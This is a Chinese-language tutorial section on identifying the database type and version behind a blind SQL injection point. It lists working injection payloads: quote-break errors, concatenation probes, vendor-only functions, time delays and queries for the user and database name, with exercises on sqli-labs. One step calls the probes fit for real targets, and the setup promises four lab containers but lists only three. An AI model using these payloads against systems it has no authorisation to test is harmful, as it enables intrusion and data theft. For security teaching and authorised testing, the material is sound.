数据库检测
========================================

本节导学
----------------------------------------
学完这一节，你能在一个盲的注入点上，用 4~6 个请求确认后端到底是 MySQL、Oracle、SQL Server 还是 PostgreSQL，并顺手拿到版本号。前置知识是 ``sql/classify`` 里的类型判断，以及布尔条件的基本写法。真实工作里库类型决定了后面全部 payload 的可用性——认错库，等于整份 payload 清单作废。

原理
----------------------------------------
每种数据库都有自己的方言：字符串拼接符号、系统变量前缀、延时函数名、版本视图名。这些方言无法被统一，因此在注入点上就变成了"指纹"。

类比：同一条街上的四家店都收现金，但你问"有没有会员卡"，只有一家会用某个特定说法回答。你不需要进门，问一句就能知道是哪家。

因果链：注入把用户数据送进 SQL 解析器 → 解析器只认自己的方言 → 方言差异会在三处暴露（报错文本、可用函数、字符串运算结果）→ 三处都能被注入点观测 → 库类型可判定。判定的关键不是"哪个 payload 有效"，而是"哪个 payload 只在某一种库上有效"。

分类与判断
----------------------------------------
按观测通道分四类，每类给一句判据：

- 报错文本：报错页里出现 ``SQL syntax``、``ORA-``、``OLE DB``、``pg_query`` 等标志词，直接定类型。判据是"错误信息里出现厂商特有的错误码或函数名"。
- 字符串拼接：``'a' 'b'`` 在 MySQL 里是 ``ab``（隐式拼接），在其它库是语法错；Oracle 与 PG 用 ``||``，SQL Server 用 ``+``。判据是"哪种拼接不报错"。
- 系统变量与内建函数：``@@version`` 属 MySQL 与 SQL Server，``v$version`` 属 Oracle，``pg_sleep`` 属 PostgreSQL。判据是"函数名或变量名是否被识别"。
- 延时行为：``sleep``、``WAITFOR DELAY``、``pg_sleep``、Oracle 的笛卡尔积重查询，各自只在自己的库上生效。判据是"响应是否稳定延迟到预期秒数"。

前置知识速查
----------------------------------------
布尔条件与注释。先确认注入点能带条件，再谈识别：``?id=1 and 1=1`` 正常、``?id=1 and 1=2`` 异常或空结果、``?id=1 -- -`` 截断后半句。

延时函数。用来把"看不见的布尔"变成"看得见的秒数"：``sleep(3)`` 是 MySQL，``WAITFOR DELAY '0:0:3'`` 是 SQL Server，``pg_sleep(3)`` 是 PostgreSQL，``dbms_lock.sleep(3)`` 是 Oracle（需执行权限）。

版本号。四家的版本号长得完全不同，是最省事的确认方式：``SELECT @@version`` 属 MySQL 与 SQL Server，``SELECT version()`` 属 MySQL 与 PostgreSQL，``SELECT banner FROM v$version`` 属 Oracle。

环境准备
----------------------------------------
准备四个容器，用于对照"同一 payload 在不同库上的表现"：

::

    docker run -d --name my -p PORT:3306 -e MYSQL_ROOT_PASSWORD=pass mysql:5.7
    docker run -d --name pg -p PORT:5432 -e POSTGRES_PASSWORD=pass postgres:14
    docker run -d --name ms -p PORT:1433 -e ACCEPT_EULA=Y -e SA_PASSWORD=Passw0rd mcr.microsoft.com/mssql/server:2019-latest

把同一句 ``'a' 'b'``、``'a'||'b'``、``'a'+'b'`` 在三个库里各跑一次，把报错文本抄下来，之后对照真实目标就能秒判。

分步实操
----------------------------------------
Step 1：先看报错
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：故意造一个语法错，读报错文本。

::

    ?id=1'

应看到：MySQL 返回 ``You have an error in your SQL syntax``；SQL Server 返回 ``Unclosed quotation mark`` 或 ``Incorrect syntax near``；Oracle 返回 ``ORA-00933``/``ORA-01756``；PostgreSQL 返回 ``ERROR: syntax error at or near``。判读：报错文本里出现厂商名或错误码前缀，直接定类型，后面几步可以跳过。

Step 2：用字符串拼接区分
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：分别提交三种拼接形式，只有一个会正常返回。

::

    ?id=1' 'a' 'b        -- MySQL 隐式拼接，得到 ab
    ?id=1'||'a'||'b      -- Oracle / PostgreSQL
    ?id=1'+'a'+'b        -- SQL Server
    ?id=1' and CONCAT('some','string')   -- 各库都有，确认能调用函数

应看到：正常返回的那一种就是对应的库。判读：如果三种全报错，说明注入点不是字符型，或注释没写对；先回到 Step 1 修好闭合方式。

Step 3：用系统变量与函数确认
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：提交各库独有的函数或变量，看谁不报错。

::

    ?id=1 and connection_id()      -- MySQL 独有
    ?id=1 and last_insert_id()     -- MySQL 独有
    ?id=1 and row_count()          -- MySQL 独有
    ?id=1 and @@pack_received      -- SQL Server 独有
    ?id=1 and @@rowcount           -- SQL Server 独有
    ?id=1 and @@SERVERNAME         -- SQL Server 独有

应看到：不报错的函数组对应的就是该库。判读：这几个函数都是无副作用的，适合在真实目标上试探；相比之下 ``benchmark`` 与笛卡尔积重查询会消耗资源，确认类型后再用。

Step 4：用延时确认并定版本
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用各组独有的延时写法，配合版本查询。

::

    ?id=1 and sleep(3)                        -- MySQL
    ?id=1; WAITFOR DELAY '00:00:10';--        -- SQL Server
    ?id=1 and pg_sleep(3)                     -- PostgreSQL

    ?id=1 and @@version                       -- MySQL / SQL Server
    ?id=1 and banner from v$version           -- Oracle，需配合 union 或子查询

应看到：响应精确延迟 3 秒或 10 秒，同时版本串出现在结果里。判读：延时对得上，是"确实在库里执行"的最强证据，比任何回显都可靠；延时对不上（比如固定 30 秒超时），通常是应用层的连接超时，不是注入生效。

Step 5：Oracle 与 PostgreSQL 的细节确认
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：这两家容易被混淆，用两三个特征再确认一次。

::

    SELECT 'a'||'oracle' --        -- Oracle 与 PG 都支持 ||
    SELECT 'a' 'b'                 -- PG 不支持隐式拼接（函数调用除外）
    SELECT version()               -- PG 返回含 PostgreSQL 字样
    SELECT banner FROM v$version WHERE rownum=1   -- Oracle 独有 rownum

应看到：``rownum`` 只有 Oracle 认，``version()`` 在 PG 上返回带 ``PostgreSQL`` 的完整串。判读：Oracle 的 ``dual`` 表也是强特征——``SELECT 1 FROM dual`` 成功即 Oracle，其它库会报"表不存在"。

Step 6：记录结论
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把库类型、版本号、当前账号三件事记下来，作为后续选 payload 的依据。

::

    ?id=1 and @@version          -- 5.7.44-log
    ?id=1 and user()             -- app@10.0.0.5
    ?id=1 and database()         -- shop

应看到：三项都能取到。判读：版本号决定函数可用性（``concat_ws`` 要 2012+，``STRING_AGG`` 要 2017+），账号决定权限边界（见 ``sql/privilege``）。

验证与判读
----------------------------------------
判定的可靠性排序：报错文本 > 独占函数 > 延时 > 版本串格式。前两者出现任意一个即可定论；只有延时可用时，必须重复三次以上，且排除网络抖动。

失败时先查三件事：闭合方式对不对（引号、括号、注释）；注入点是否数字型（数字型不需要闭合引号）；过滤是否把函数名吃掉了（改用无括号写法或编码）。

常见坑
----------------------------------------
- 把 MySQL 的 ``--`` 直接套到 SQL Server：MSSQL 里 ``--`` 也要跟空格，但 ``#`` 不存在，混用会导致注释失败。
- 用 ``sleep`` 测 SQL Server：MSSQL 没有 ``sleep``，一定是语法错，容易被误判成"过滤了"。
- 认为 ``||`` 是 Oracle 专有：PostgreSQL 也支持，必须再用 ``rownum`` 或 ``version()`` 区分。
- 忽略中间件代理：有些 WAF 会重写报错页，导致四种库报错看起来一样，这时只能靠延时与函数可用性判断。
- 只测一种闭合方式就下结论：单引号、双引号、右括号三种都试一遍才算测完。

练习
----------------------------------------
1. 在 sqli-labs 上分别找出一个 MySQL 与一个 PostgreSQL 关卡，用 Step 2 的三种拼接各验一次。
2. 写一份"四库指纹对照表"，只记录你实测过的报错文本。
3. 用延时法在无回显的关卡上判定库类型，记录三次耗时。
4. 综合题：目标过滤了 ``version``、``sleep`` 与 ``@@``，只用拼接与 ``rownum``/``dual`` 判定库类型。

小结
----------------------------------------
库类型靠方言差异判定：报错文本最快，独占函数最稳，延时最通用但最慢。先定类型与版本，再决定用哪一套 payload。

参考链接
----------------------------------------
- `MySQL: 内建函数 <https://dev.mysql.com/doc/refman/8.0/en/built-in-function-reference.html>`_
- `PostgreSQL: 字符串函数与操作符 <https://www.postgresql.org/docs/current/functions-string.html>`_
- `Microsoft: Transact-SQL 参考 <https://learn.microsoft.com/en-us/sql/t-sql/language-reference>`_
- `PortSwigger: SQL Injection <https://portswigger.net/web-security/sql-injection>`_